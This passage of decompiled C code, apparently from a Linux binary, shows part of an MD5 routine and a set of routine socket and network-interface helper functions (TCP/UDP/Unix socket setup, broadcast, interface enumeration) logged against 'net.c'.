  uVar1 = (uVar1 >> 0x1c | uVar1 * 0x10) + uVar4;
  uVar2 = (uVar3 ^ uVar1 ^ uVar4) + param_2[4] + uVar2 + 0x4bdecfa9;
  uVar2 = (uVar2 >> 0x15 | uVar2 * 0x800) + uVar1;
  uVar3 = (uVar4 ^ uVar2 ^ uVar1) + param_2[7] + uVar3 + 0xf6bb4b60;
  uVar3 = (uVar3 >> 0x10 | uVar3 * 0x10000) + uVar2;
  uVar4 = (uVar1 ^ uVar3 ^ uVar2) + param_2[10] + uVar4 + 0xbebfbc70;
  uVar4 = (uVar4 >> 9 | uVar4 * 0x800000) + uVar3;
  uVar1 = (uVar2 ^ uVar4 ^ uVar3) + param_2[0xd] + uVar1 + 0x289b7ec6;
  uVar1 = (uVar1 >> 0x1c | uVar1 * 0x10) + uVar4;
  uVar2 = (uVar3 ^ uVar1 ^ uVar4) + *param_2 + uVar2 + 0xeaa127fa;
  uVar2 = (uVar2 >> 0x15 | uVar2 * 0x800) + uVar1;
  uVar3 = (uVar4 ^ uVar2 ^ uVar1) + param_2[3] + uVar3 + 0xd4ef3085;
  uVar3 = (uVar3 >> 0x10 | uVar3 * 0x10000) + uVar2;
  uVar4 = (uVar1 ^ uVar3 ^ uVar2) + param_2[6] + uVar4 + 0x4881d05;
  uVar4 = (uVar4 >> 9 | uVar4 * 0x800000) + uVar3;
  uVar1 = (uVar2 ^ uVar4 ^ uVar3) + param_2[9] + uVar1 + 0xd9d4d039;
  uVar1 = (uVar1 >> 0x1c | uVar1 * 0x10) + uVar4;
  uVar2 = (uVar3 ^ uVar1 ^ uVar4) + param_2[0xc] + uVar2 + 0xe6db99e5;
  uVar2 = (uVar2 >> 0x15 | uVar2 * 0x800) + uVar1;
  uVar3 = (uVar4 ^ uVar2 ^ uVar1) + param_2[0xf] + uVar3 + 0x1fa27cf8;
  uVar3 = (uVar3 >> 0x10 | uVar3 * 0x10000) + uVar2;
  uVar4 = (uVar1 ^ uVar3 ^ uVar2) + param_2[2] + uVar4 + 0xc4ac5665;
  uVar4 = (uVar4 >> 9 | uVar4 * 0x800000) + uVar3;
  uVar1 = (uVar3 ^ (~uVar2 | uVar4)) + *param_2 + uVar1 + 0xf4292244;
  uVar1 = (uVar1 >> 0x1a | uVar1 * 0x40) + uVar4;
  uVar2 = (uVar4 ^ (~uVar3 | uVar1)) + param_2[7] + uVar2 + 0x432aff97;
  uVar2 = (uVar2 >> 0x16 | uVar2 * 0x400) + uVar1;
  uVar3 = (uVar1 ^ (~uVar4 | uVar2)) + param_2[0xe] + uVar3 + 0xab9423a7;
  uVar3 = (uVar3 >> 0x11 | uVar3 * 0x8000) + uVar2;
  uVar4 = (uVar2 ^ (~uVar1 | uVar3)) + param_2[5] + uVar4 + 0xfc93a039;
  uVar4 = (uVar4 >> 0xb | uVar4 * 0x200000) + uVar3;
  uVar1 = (uVar3 ^ (~uVar2 | uVar4)) + param_2[0xc] + uVar1 + 0x655b59c3;
  uVar1 = (uVar1 >> 0x1a | uVar1 * 0x40) + uVar4;
  uVar2 = (uVar4 ^ (~uVar3 | uVar1)) + param_2[3] + uVar2 + 0x8f0ccc92;
  uVar2 = (uVar2 >> 0x16 | uVar2 * 0x400) + uVar1;
  uVar3 = ((uVar1 ^ (~uVar4 | uVar2)) + param_2[10] + uVar3) - 0x100b83;
  uVar3 = (uVar3 >> 0x11 | uVar3 * 0x8000) + uVar2;
  uVar4 = (uVar2 ^ (~uVar1 | uVar3)) + param_2[1] + uVar4 + 0x85845dd1;
  uVar4 = (uVar4 >> 0xb | uVar4 * 0x200000) + uVar3;
  uVar1 = (uVar3 ^ (~uVar2 | uVar4)) + param_2[8] + uVar1 + 0x6fa87e4f;
  uVar1 = (uVar1 >> 0x1a | uVar1 * 0x40) + uVar4;
  uVar2 = (uVar4 ^ (~uVar3 | uVar1)) + param_2[0xf] + uVar2 + 0xfe2ce6e0;
  uVar2 = (uVar2 >> 0x16 | uVar2 * 0x400) + uVar1;
  uVar3 = (uVar1 ^ (~uVar4 | uVar2)) + param_2[6] + uVar3 + 0xa3014314;
  uVar3 = (uVar3 >> 0x11 | uVar3 * 0x8000) + uVar2;
  uVar4 = (uVar2 ^ (~uVar1 | uVar3)) + param_2[0xd] + uVar4 + 0x4e0811a1;
  uVar4 = (uVar4 >> 0xb | uVar4 * 0x200000) + uVar3;
  uVar1 = (uVar3 ^ (~uVar2 | uVar4)) + param_2[4] + uVar1 + 0xf7537e82;
  uVar1 = (uVar1 >> 0x1a | uVar1 * 0x40) + uVar4;
  uVar2 = (uVar4 ^ (~uVar3 | uVar1)) + param_2[0xb] + uVar2 + 0xbd3af235;
  uVar2 = (uVar2 >> 0x16 | uVar2 * 0x400) + uVar1;
  uVar3 = (uVar1 ^ (~uVar4 | uVar2)) + param_2[2] + uVar3 + 0x2ad7d2bb;
  uVar3 = (uVar3 >> 0x11 | uVar3 * 0x8000) + uVar2;
  uVar4 = (uVar2 ^ (~uVar1 | uVar3)) + param_2[9] + uVar4 + 0xeb86d391;
  *param_1 = *param_1 + uVar1;
  param_1[1] = param_1[1] + (uVar4 >> 0xb | uVar4 * 0x200000) + uVar3;
  param_1[2] = param_1[2] + uVar3;
  param_1[3] = param_1[3] + uVar2;
  return;
}



/* FUNCTION MD5 @ 0806496e */

uchar * MD5(uchar *d,size_t n,uchar *md)

{
  uchar *puVar1;
  undefined1 local_5c [88];
  
  MD5Init(local_5c);
  MD5Update(local_5c,d,n);
  puVar1 = (uchar *)MD5Final(md,local_5c);
  return puVar1;
}



/* FUNCTION get_hostname @ 080649ac */

undefined1 * get_hostname(void)

{
  int iVar1;
  undefined1 *local_8;
  
  iVar1 = gethostname(hn_4143,0xff);
  if (iVar1 < 0) {
    local_8 = (undefined1 *)0x0;
  }
  else {
    local_8 = hn_4143;
  }
  return local_8;
}



/* FUNCTION gethostaddr @ 080649df */

undefined4 gethostaddr(char *param_1,undefined2 *param_2)

{
  hostent *phVar1;
  undefined4 local_18;
  
  if (param_1 == (char *)0x0) {
    param_1 = (char *)get_hostname();
  }
  phVar1 = gethostbyname(param_1);
  if (phVar1 == (hostent *)0x0) {
    local_18 = 0xffffffff;
  }
  else {
    *(undefined4 *)(param_2 + 2) = *(undefined4 *)*phVar1->h_addr_list;
    *param_2 = 2;
    local_18 = 0;
  }
  return local_18;
}



/* FUNCTION getsockerr @ 08064a36 */

undefined4 getsockerr(int param_1)

{
  int iVar1;
  undefined4 local_18;
  socklen_t local_c;
  undefined4 local_8;
  
  local_c = 4;
  iVar1 = getsockopt(param_1,1,4,&local_8,&local_c);
  if (iVar1 < 0) {
    local_18 = 0xffffffff;
  }
  else {
    local_18 = local_8;
  }
  return local_18;
}



/* FUNCTION tcp_connect @ 08064a84 */

int tcp_connect(int param_1,sockaddr *param_2,socklen_t param_3)

{
  int iVar1;
  undefined4 local_10;
  undefined4 local_c;
  int local_8;
  
  local_8 = 0;
  iVar1 = is_valid_addr(param_2,param_3);
  if ((iVar1 != 0) && (param_2->sa_family == 2)) {
    if (param_1 < 1) {
      param_1 = socket(2,1,6);
      if (param_1 < 0) {
        logsyserr(0,"tcp_connect","net.c",0x48);
        return -1;
      }
      local_8 = 1;
    }
    local_10 = 1;
    local_c = 5;
    iVar1 = setsockopt(param_1,1,0xd,&local_10,8);
    if (iVar1 < 0) {
      logsyserr(0,"tcp_connect","net.c",0x50);
    }
    else {
      iVar1 = connect(param_1,param_2,param_3);
      if (-1 < iVar1) {
        return param_1;
      }
      logsyserr(0,"tcp_connect","net.c",0x55);
    }
    if (local_8 != 0) {
      dlog(0,"tcp_connect","net.c",0x61,"close %d",param_1);
      close(param_1);
    }
  }
  return -1;
}



/* FUNCTION tcp_bind @ 08064c2b */

int tcp_bind(int param_1,sockaddr *param_2,socklen_t param_3)

{
  int iVar1;
  undefined4 local_c;
  int local_8;
  
  local_8 = 0;
  iVar1 = is_valid_addr(param_2,param_3);
  if ((iVar1 != 0) && (param_2->sa_family == 2)) {
    local_c = 1;
    if (param_1 < 1) {
      param_1 = socket(2,1,6);
      if (param_1 < 0) {
        logsyserr(0,"tcp_bind","net.c",0x74);
        return -1;
      }
      local_8 = 1;
    }
    iVar1 = setsockopt(param_1,1,2,&local_c,4);
    if (iVar1 < 0) {
      logsyserr(0,"tcp_bind","net.c",0x7c);
    }
    else {
      iVar1 = bind(param_1,param_2,param_3);
      if (-1 < iVar1) {
        return param_1;
      }
      logsyserr(0,"tcp_bind","net.c",0x81);
    }
    if (local_8 != 0) {
      close(param_1);
    }
  }
  return -1;
}



/* FUNCTION tcp_listen @ 08064d98 */

int tcp_listen(undefined4 param_1,short *param_2,undefined4 param_3)

{
  int iVar1;
  int local_18;
  undefined4 local_c;
  undefined4 local_8;
  
  local_18 = tcp_bind(param_1,param_2,param_3);
  if (local_18 < 0) {
    local_18 = -1;
  }
  else {
    iVar1 = is_valid_addr(param_2,param_3);
    if (iVar1 == 0) {
      local_18 = -1;
    }
    else if (*param_2 == 2) {
      local_c = 1;
      local_8 = 5;
      iVar1 = setsockopt(local_18,1,0xd,&local_c,8);
      if (iVar1 < 0) {
        logsyserr(0,"tcp_listen","net.c",0x9e);
        local_18 = -1;
      }
      else {
        iVar1 = listen(local_18,8);
        if (iVar1 < 0) {
          logsyserr(0,"tcp_listen","net.c",0xa3);
          local_18 = -1;
        }
      }
    }
    else {
      local_18 = -1;
    }
  }
  return local_18;
}



/* FUNCTION udp_connect @ 08064ebf */

int udp_connect(int param_1,sockaddr *param_2,undefined4 param_3)

{
  bool bVar1;
  int iVar2;
  int local_18;
  
  bVar1 = false;
  iVar2 = is_valid_addr(param_2,param_3);
  if (iVar2 == 0) {
    local_18 = -1;
  }
  else if (param_2->sa_family == 2) {
    if (param_1 < 1) {
      param_1 = socket(2,2,0x11);
      if (param_1 < 0) {
        logsyserr(0,"udp_connect","net.c",0xbb);
        return -1;
      }
      bVar1 = true;
    }
    iVar2 = connect(param_1,param_2,0x10);
    if (iVar2 < 0) {
      logsyserr(0,"udp_connect","net.c",0xc2);
      if (bVar1) {
        close(param_1);
      }
      local_18 = -1;
    }
    else {
      local_18 = param_1;
    }
  }
  else {
    local_18 = -1;
  }
  return local_18;
}



/* FUNCTION udp_bind @ 08064fcf */

int udp_bind(int param_1,sockaddr *param_2,socklen_t param_3)

{
  int iVar1;
  long lVar2;
  int *piVar3;
  undefined4 local_30;
  undefined4 local_2c;
  sockaddr local_28;
  undefined4 local_18;
  int local_14;
  sockaddr *local_10;
  int local_c;
  ushort local_6;
  
  local_14 = 0;
  iVar1 = is_valid_addr(param_2,param_3);
  if (iVar1 == 0) {
    logfail(0,"udp_bind","net.c",0xd9);
    return -1;
  }
  if (param_2->sa_family != 2) {
    return -1;
  }
  local_18 = 1;
  local_10 = param_2;
  if (param_1 < 1) {
    param_1 = socket(2,2,0);
    if (param_1 < 0) {
      logsyserr(0,"udp_bind","net.c",0xe4);
      return -1;
    }
    local_14 = 1;
  }
  iVar1 = setsockopt(param_1,1,2,&local_18,4);
  if (iVar1 < 0) {
    logsyserr(0,"udp_bind","net.c",0xec);
  }
  else if (((*(uint *)(param_2->sa_data + 2) & 0xff) < 0xe0) ||
          (0xef < (*(uint *)(param_2->sa_data + 2) & 0xff))) {
    if (*(short *)local_10->sa_data == 0) {
      for (local_c = 0; local_c < 100; local_c = local_c + 1) {
        lVar2 = random();
        local_6 = (ushort)lVar2;
        if (local_6 < 5000) {
          local_6 = local_6 + 5000;
        }
        *(ushort *)local_10->sa_data = local_6;
        iVar1 = bind(param_1,param_2,param_3);
        if (-1 < iVar1) break;
        piVar3 = __errno_location();
        if (*piVar3 != 0x16) {
          logsyserr(0,"udp_bind","net.c",0x11a);
          goto LAB_0806533b;
        }
      }
      if (local_c != 100) {
        return param_1;
      }
      logsyserr(0,"udp_bind","net.c",0x123);
    }
    else {
      iVar1 = bind(param_1,param_2,param_3);
      if (-1 < iVar1) {
        return param_1;
      }
      logsyserr(0,"udp_bind","net.c",300);
    }
  }
  else {
    local_28.sa_data[2] = '\0';
    local_28.sa_data[3] = '\0';
    local_28.sa_data[4] = '\0';
    local_28.sa_data[5] = '\0';
    local_28.sa_data[6] = '\0';
    local_28.sa_data[7] = '\0';
    local_28.sa_data[8] = '\0';
    local_28.sa_data[9] = '\0';
    local_28.sa_data[10] = '\0';
    local_28.sa_data[0xb] = '\0';
    local_28.sa_data[0xc] = '\0';
    local_28.sa_data[0xd] = '\0';
    local_28.sa_family = 2;
    local_28.sa_data[0] = '\0';
    local_28.sa_data[1] = '\0';
    local_28.sa_data._2_4_ = htonl(0);
    local_28.sa_data[0] = param_2->sa_data[0];
    local_28.sa_data[1] = param_2->sa_data[1];
    iVar1 = bind(param_1,&local_28,0x10);
    if (iVar1 < 0) {
      logsyserr(0,"udp_bind","net.c",0xfd);
    }
    else {
      local_30 = *(undefined4 *)(param_2->sa_data + 2);
      local_2c = 0;
      iVar1 = setsockopt(param_1,0,0x23,&local_30,8);
      if (-1 < iVar1) {
        return param_1;
      }
      logsyserr(0,"udp_bind","net.c",0x105);
    }
  }
LAB_0806533b:
  if (local_14 != 0) {
    close(param_1);
  }
  return -1;
}



/* FUNCTION unix_listen @ 08065358 */

int unix_listen(int param_1,char *param_2)

{
  int iVar1;
  sockaddr local_76 [6];
  int local_8;
  
  local_8 = 0;
  if (param_1 < 0) {
    param_1 = socket(1,1,0);
    if (param_1 < 0) {
      logsyserr(0,"unix_listen","net.c",0x144);
      return -1;
    }
    local_8 = 1;
  }
  unlink(param_2);
  memset(local_76,0,0x6e);
  local_76[0].sa_family = 1;
  strncpy(local_76[0].sa_data,param_2,0x6b);
  iVar1 = bind(param_1,local_76,0x6e);
  if (iVar1 == 0) {
    iVar1 = listen(param_1,1);
    if (iVar1 == 0) {
      return param_1;
    }
    logsyserr(0,"unix_listen","net.c",0x156);
  }
  else {
    logsyserr(0,"unix_listen","net.c",0x151);
  }
  if (local_8 != 0) {
    close(param_1);
  }
  return -1;
}



/* FUNCTION unix_connect @ 080654c8 */

int unix_connect(int param_1,char *param_2)

{
  char cVar1;
  int iVar2;
  uint uVar3;
  char *pcVar4;
  int local_8c;
  sockaddr local_7e [6];
  int local_10;
  socklen_t local_c;
  
  local_10 = 0;
  if (param_1 < 0) {
    param_1 = socket(1,1,0);
    if (param_1 < 0) {
      logsyserr(0,"unix_connect","net.c",0x16a);
      return -1;
    }
    local_10 = 1;
  }
  memset(local_7e,0,0x6e);
  local_7e[0].sa_family = 1;
  strncpy(local_7e[0].sa_data,param_2,0x6b);
  uVar3 = 0xffffffff;
  pcVar4 = local_7e[0].sa_data;
  do {
    if (uVar3 == 0) break;
    uVar3 = uVar3 - 1;
    cVar1 = *pcVar4;
    pcVar4 = pcVar4 + 1;
  } while (cVar1 != '\0');
  local_c = ~uVar3 + 1;
  iVar2 = connect(param_1,local_7e,local_c);
  if (iVar2 == 0) {
    local_8c = param_1;
  }
  else {
    logsyserr(0,"unix_connect","net.c",0x176);
    if (local_10 != 0) {
      close(param_1);
    }
    local_8c = -1;
  }
  return local_8c;
}



/* FUNCTION unix_datagram_listen @ 08065623 */

int unix_datagram_listen(int param_1,char *param_2)

{
  int iVar1;
  int local_88;
  sockaddr local_76 [6];
  int local_8;
  
  local_8 = 0;
  if (param_1 < 0) {
    param_1 = socket(1,2,0);
    if (param_1 < 0) {
      logsyserr(0,"unix_datagram_listen","net.c",0x188);
      return -1;
    }
    local_8 = 1;
  }
  unlink(param_2);
  memset(local_76,0,0x6e);
  local_76[0].sa_family = 1;
  strncpy(local_76[0].sa_data,param_2,0x6c);
  iVar1 = bind(param_1,local_76,0x6e);
  if (iVar1 == 0) {
    local_88 = param_1;
  }
  else {
    logsyserr(0,"unix_datagram_listen","net.c",0x197);
    if (local_8 != 0) {
      close(param_1);
    }
    local_88 = -1;
  }
  return local_88;
}



/* FUNCTION send_ctlmsg @ 08065756 */

ssize_t send_ctlmsg(undefined4 param_1,char *param_2)

{
  char cVar1;
  int iVar2;
  uint uVar3;
  int *piVar4;
  char *pcVar5;
  undefined1 local_6c [24];
  char *local_54;
  int *local_50;
  ssize_t local_4c;
  char *local_48;
  uint local_44 [5];
  char **local_30;
  undefined4 local_2c;
  int *local_28;
  int local_24;
  undefined4 local_20;
  ssize_t local_1c;
  undefined4 *local_18;
  uint local_14;
  int *local_10;
  int local_c;
  
  piVar4 = (int *)local_6c;
  local_44[3] = 0;
  local_44[4] = 0;
  local_28 = (int *)0x0;
  local_24 = 0;
  local_20 = 0;
  local_48 = param_2;
  uVar3 = 0xffffffff;
  local_54 = param_2;
  pcVar5 = param_2;
  do {
    if (uVar3 == 0) break;
    uVar3 = uVar3 - 1;
    cVar1 = *pcVar5;
    pcVar5 = pcVar5 + 1;
  } while (cVar1 != '\0');
  local_44[0] = ~uVar3;
  local_44[1] = *(undefined4 *)(param_2 + 0x28);
  local_44[2] = *(undefined4 *)(param_2 + 0x2c);
  local_30 = &local_48;
  local_2c = 2;
  if (*(int *)(param_2 + 0x24) != 0) {
    local_c = *(int *)(param_2 + 0x24) * 4 + 0xc;
    iVar2 = -(*(int *)(param_2 + 0x24) * 4 + 0x2aU & 0xfffffff0);
    piVar4 = (int *)(local_6c + iVar2);
    local_50 = (int *)(local_6c + iVar2 + 0x1c);
    local_10 = local_50;
    *local_50 = local_c;
    *(undefined4 *)((int)local_44 + iVar2 + -8) = 1;
    *(undefined4 *)((int)local_44 + iVar2 + -4) = 1;
    local_18 = (undefined4 *)((int)local_44 + iVar2);
    for (local_14 = 0; local_14 < *(uint *)(param_2 + 0x24); local_14 = local_14 + 1) {
      *local_18 = *(undefined4 *)(*(int *)(param_2 + 0x20) + local_14 * 4);
      local_18 = local_18 + 1;
    }
    local_28 = local_50;
    local_24 = local_c;
  }
  piVar4[2] = 0;
  piVar4[1] = (int)(local_44 + 3);
  *piVar4 = param_1;
  piVar4[-1] = 0x80658b4;
  local_4c = sendmsg(*piVar4,(msghdr *)piVar4[1],piVar4[2]);
  if (local_4c < 0) {
    local_1c = local_4c;
    piVar4[3] = 0x1c8;
    piVar4[2] = (int)"net.c";
    piVar4[1] = (int)"send_ctlmsg";
    *piVar4 = 0;
    piVar4[-1] = 0x80658e1;
    logsyserr();
    local_4c = -1;
  }
  return local_4c;
}



/* FUNCTION recv_ctlmsg @ 080658f8 */

ssize_t recv_ctlmsg(undefined4 param_1,char *param_2)

{
  char cVar1;
  int iVar2;
  uint uVar3;
  uint uVar4;
  int *piVar5;
  undefined1 *puVar6;
  char *pcVar7;
  undefined1 *puVar8;
  undefined1 local_107c [28];
  char *local_1060;
  char *local_105c;
  undefined1 *local_1058;
  ssize_t local_1054;
  undefined1 local_1044 [4096];
  undefined1 *local_44;
  undefined4 local_40;
  undefined4 local_3c;
  undefined4 local_38;
  undefined1 **local_34;
  undefined4 local_30;
  undefined1 *local_2c;
  int local_28;
  undefined4 local_24;
  uint local_20;
  ssize_t local_1c;
  undefined1 *local_18;
  int local_14;
  
  piVar5 = (int *)local_107c;
  local_3c = 0;
  local_38 = 0;
  local_2c = (undefined1 *)0x0;
  local_28 = 0;
  local_44 = local_1044;
  local_40 = 0x1000;
  local_34 = &local_44;
  local_30 = 1;
  if (*(int *)(param_2 + 0x24) != 0) {
    local_28 = *(int *)(param_2 + 0x24) * 4 + 0xc;
    iVar2 = -(*(int *)(param_2 + 0x24) * 4 + 0x2aU & 0xfffffff0);
    piVar5 = (int *)(local_107c + iVar2);
    local_2c = local_107c + iVar2 + 0x1c;
    local_1058 = local_2c;
    local_18 = local_2c;
    local_14 = local_28;
  }
  local_24 = 0;
  piVar5[2] = 0;
  piVar5[1] = (int)&local_3c;
  *piVar5 = param_1;
  piVar5[-1] = 0x80659d8;
  local_20 = recvmsg(*piVar5,(msghdr *)piVar5[1],piVar5[2]);
  if ((int)local_20 < 0) {
    piVar5[3] = 0x1eb;
    piVar5[2] = (int)"net.c";
    piVar5[1] = (int)"recv_ctlmsg";
    *piVar5 = 0;
    piVar5[-1] = 0x8065a05;
    logsyserr();
    local_1054 = -1;
  }
  else {
    piVar5[2] = 0x20;
    piVar5[1] = (int)local_1044;
    *piVar5 = (int)param_2;
    piVar5[-1] = 0x8065a37;
    local_1c = local_20;
    strncpy((char *)*piVar5,(char *)piVar5[1],piVar5[2]);
    uVar3 = 0xffffffff;
    local_105c = param_2;
    pcVar7 = param_2;
    do {
      if (uVar3 == 0) break;
      uVar3 = uVar3 - 1;
      cVar1 = *pcVar7;
      pcVar7 = pcVar7 + 1;
    } while (cVar1 != '\0');
    local_20 = (local_20 - (~uVar3 - 1)) - 1;
    if (*(uint *)(param_2 + 0x2c) < local_20) {
      local_20 = *(uint *)(param_2 + 0x2c);
    }
    uVar3 = 0xffffffff;
    local_1060 = param_2;
    pcVar7 = param_2;
    do {
      if (uVar3 == 0) break;
      uVar3 = uVar3 - 1;
      cVar1 = *pcVar7;
      pcVar7 = pcVar7 + 1;
    } while (cVar1 != '\0');
    puVar6 = local_1044 + ~uVar3;
    puVar8 = *(undefined1 **)(param_2 + 0x28);
    for (uVar4 = local_20; uVar4 != 0; uVar4 = uVar4 - 1) {
      *puVar8 = *puVar6;
      puVar6 = puVar6 + 1;
      puVar8 = puVar8 + 1;
    }
    *(uint *)(param_2 + 0x2c) = local_20;
    if (local_28 != 0) {
      puVar6 = local_2c + 0xc;
      puVar8 = *(undefined1 **)(param_2 + 0x20);
      for (local_28 = local_28 + -0xc; local_28 != 0; local_28 = local_28 + -1) {
        *puVar8 = *puVar6;
        puVar6 = puVar6 + 1;
        puVar8 = puVar8 + 1;
      }
    }
    local_1054 = local_1c;
  }
  return local_1054;
}



/* FUNCTION broadcast @ 08065b07 */

ssize_t broadcast(int param_1,void *param_2,size_t param_3,int param_4,undefined4 param_5)

{
  int iVar1;
  socklen_t __addr_len;
  ssize_t local_18;
  undefined4 local_14;
  ssize_t local_10;
  int local_c;
  int local_8;
  
  local_10 = -1;
  local_14 = 1;
  iVar1 = setsockopt(param_1,1,6,&local_14,4);
  if (iVar1 < 0) {
    logsyserr(0,"broadcast","net.c",0x208);
    local_18 = -1;
  }
  else {
    local_c = get_ifi_info(param_1,4);
    if (local_c == 0) {
      logfail(0,"broadcast","net.c",0x20d);
      local_18 = -1;
    }
    else {
      local_8 = local_c;
      while (local_8 != 0) {
        if (*(int *)(local_8 + 0x24) == 0) {
          local_8 = *(int *)(local_8 + 0x2c);
        }
        else {
          setsockport(*(undefined4 *)(local_8 + 0x24),param_5);
          __addr_len = socklen(*(undefined4 *)(local_8 + 0x24));
          local_10 = sendto(param_1,param_2,param_3,param_4,*(sockaddr **)(local_8 + 0x24),
                            __addr_len);
          if (local_10 < 0) {
            logsyserr(0,"broadcast","net.c",0x219);
            break;
          }
          local_8 = *(int *)(local_8 + 0x2c);
        }
      }
      free_ifi_info(local_c);
      local_18 = local_10;
    }
  }
  return local_18;
}



/* FUNCTION wait_socket @ 08065c93 */

int wait_socket(int param_1,short param_2,int param_3)

{
  int local_18;
  pollfd local_10;
  
  local_10.fd = param_1;
  local_10.events = param_2;
  local_10.revents = 0;
  local_18 = poll(&local_10,1,param_3);
  if (0 < local_18) {
    local_18 = (int)local_10.revents;
  }
  return local_18;
}



/* FUNCTION ifaddr_match @ 08065ce4 */

undefined4 ifaddr_match(short *param_1,short *param_2)

{
  undefined4 local_18;
  
  if (*param_1 == *param_2) {
    if ((*param_1 == 2) &&
       ((*(int *)(param_1 + 2) == 0 || (*(int *)(param_1 + 2) == *(int *)(param_2 + 2))))) {
      local_18 = 1;
    }
    else {
      local_18 = 0;
    }
  }
  else {
    local_18 = 0;
  }
  return local_18;
}



/* FUNCTION get_ifi_info @ 08065d4f */

uint get_ifi_info(int param_1,uint param_2)

{
  int iVar1;
  int *piVar2;
  uint *puVar3;
  void *pvVar4;
  socklen_t local_f0;
  sockaddr local_ec [8];
  uint local_6c;
  uint local_68;
  uint local_64;
  uint local_60;
  uint local_5c;
  uint local_58;
  uint local_54;
  uint local_50;
  size_t local_4c;
  uint *local_48;
  uint local_44;
  uint local_40;
  uint local_3c;
  uint local_38;
  uint local_34;
  uint *local_30;
  uint *local_2c;
  uint local_28;
  size_t local_24;
  size_t local_20;
  uint local_1c;
  uint *local_18;
  uint *local_14;
  char *local_10;
  uint *local_c;
  uint *local_8;
  
  local_f0 = 0x80;
  iVar1 = getsockname(param_1,local_ec,&local_f0);
  if (iVar1 < 0) {
    return 0;
  }
  local_28 = (uint)local_ec[0].sa_family;
  local_20 = 0;
  local_24 = 0xc80;
  do {
    local_48 = malloc(local_24);
    if (local_48 == (uint *)0x0) {
      return 0;
    }
    local_4c = local_24;
    local_14 = local_48;
    iVar1 = ioctl(param_1,0x8912,&local_4c);
    if (iVar1 < 0) {
      piVar2 = __errno_location();
      if ((*piVar2 != 0x16) || (local_20 != 0)) {
        logfail(0,"get_ifi_info","net.c",0x263);
        return 0;
      }
    }
    else {
      if (local_4c == local_20) {
        local_34 = 0;
        local_2c = &local_34;
        local_44 = local_44 & 0xffffff00;
        local_18 = local_14;
        while( true ) {
          do {
            do {
              if ((uint *)(local_4c + (int)local_14) <= local_18) {
                free(local_14);
                return local_34;
              }
              local_c = local_18;
              local_24 = 0x10;
              puVar3 = local_18 + 4;
              local_18 = local_18 + 8;
              iVar1 = ifaddr_match(local_ec,puVar3);
            } while ((iVar1 == 0) ||
                    ((local_10 = strchr((char *)local_c,0x3a), local_10 != (char *)0x0 &&
                     ((param_2 & 1) == 0))));
            local_44 = *local_c;
            local_40 = local_c[1];
            local_3c = local_c[2];
            local_38 = local_c[3];
            local_6c = *local_c;
            local_68 = local_c[1];
            local_64 = local_c[2];
            local_60 = local_c[3];
            local_5c = local_c[4];
            local_58 = local_c[5];
            local_54 = local_c[6];
            local_50 = local_c[7];
            ioctl(param_1,0x8913,&local_6c);
            local_1c = (uint)(short)local_5c;
          } while (((local_1c & 1) == 0) || (((local_1c & 8) != 0 && ((param_2 & 2) == 0))));
          local_30 = calloc(1,0x30);
          if (local_30 == (uint *)0x0) break;
          *local_2c = (uint)local_30;
          local_2c = local_30 + 0xb;
          *(short *)((int)local_30 + 0x1a) = (short)local_1c;
          *local_30 = *local_c;
          local_30[1] = local_c[1];
          local_30[2] = local_c[2];
          local_30[3] = local_c[3];
          *(undefined1 *)((int)local_30 + 0xf) = 0;
          if (((short)local_c[4] == 2) && (local_8 = local_c + 4, local_30[7] == 0)) {
            pvVar4 = calloc(1,0x10);
            local_30[7] = (uint)pvVar4;
            *(undefined2 *)((int)local_8 + 2) = local_ec[0].sa_data._0_2_;
            puVar3 = (uint *)local_30[7];
            *puVar3 = *local_8;
            puVar3[1] = local_8[1];
            puVar3[2] = local_8[2];
            puVar3[3] = local_8[3];
            if (((local_1c & 2) != 0) && ((param_2 & 4) != 0)) {
              ioctl(param_1,0x8919,&local_6c);
              local_8 = &local_5c;
              pvVar4 = calloc(1,0x10);
              local_30[9] = (uint)pvVar4;
              puVar3 = (uint *)local_30[9];
              *puVar3 = *local_8;
              puVar3[1] = local_8[1];
              puVar3[2] = local_8[2];
              puVar3[3] = local_8[3];
            }
            if (((local_1c & 0x10) != 0) && ((param_2 & 8) != 0)) {
              ioctl(param_1,0x8917,&local_6c);
              local_8 = &local_5c;
              pvVar4 = calloc(1,0x10);
              local_30[10] = (uint)pvVar4;
              puVar3 = (uint *)local_30[10];
              *puVar3 = *local_8;
              puVar3[1] = local_8[1];
              puVar3[2] = local_8[2];
              puVar3[3] = local_8[3];
            }
            if ((param_2 & 0x10) != 0) {
              ioctl(param_1,0x891b,&local_6c);
              local_8 = &local_5c;
              pvVar4 = calloc(1,0x10);
              local_30[8] = (uint)pvVar4;
              puVar3 = (uint *)local_30[8];
              *puVar3 = *local_8;
              puVar3[1] = local_8[1];
              puVar3[2] = local_8[2];
              puVar3[3] = local_8[3];
            }
          }
        }
        return local_34;
      }
      local_20 = local_4c;
    }
    local_24 = local_24 + 0x140;
    free(local_14);
  } while( true );
}



/* FUNCTION free_ifi_info @ 080661db */

void free_ifi_info(void *param_1)

{
  void *pvVar1;
  void *local_c;
  
  local_c = param_1;
  while (local_c != (void *)0x0) {
    if (*(int *)((int)local_c + 0x1c) != 0) {
      free(*(void **)((int)local_c + 0x1c));
    }
    if (*(int *)((int)local_c + 0x24) != 0) {
      free(*(void **)((int)local_c + 0x24));
    }
    if (*(int *)((int)local_c + 0x28) != 0) {
      free(*(void **)((int)local_c + 0x28));
    }
    if (*(int *)((int)local_c + 0x20) != 0) {
      free(*(void **)((int)local_c + 0x20));
    }
    pvVar1 = *(void **)((int)local_c + 0x2c);
    free(local_c);
    local_c = pvVar1;
  }
  return;
}



/* FUNCTION is_lan_addr @ 0806626b */

undefined4 is_lan_addr(short param_1)

{
  undefined4 local_8;
  
  if (((char)param_1 == '\n') || ((char)param_1 == '\x7f')) {
    local_8 = 1;
  }
  else if (param_1 == -0x5740) {
    local_8 = 1;
  }
  else {
    local_8 = 0;
  }
  return local_8;
}



/* FUNCTION ifi_dest_match @ 080662ac */

int ifi_dest_match(int param_1,short *param_2)

{
  short sVar1;
  undefined2 uVar2;
  uint uVar3;
  uint uVar4;
  uint uVar5;
  undefined4 uVar6;
  int iVar7;
  int local_30;
  int local_20;
  uint local_14;
  int local_10;
  
  local_20 = 0;
  if (**(short **)(param_1 + 0x1c) == *param_2) {
    if (*param_2 == 2) {
      uVar3 = *(uint *)(*(int *)(param_1 + 0x1c) + 4);
      uVar4 = *(uint *)(*(int *)(param_1 + 0x20) + 4);
      uVar5 = *(uint *)(param_2 + 2);
      if ((uVar3 & uVar4) == (uVar4 & uVar5)) {
        local_20 = 5;
      }
      else {
        local_14 = 0xff;
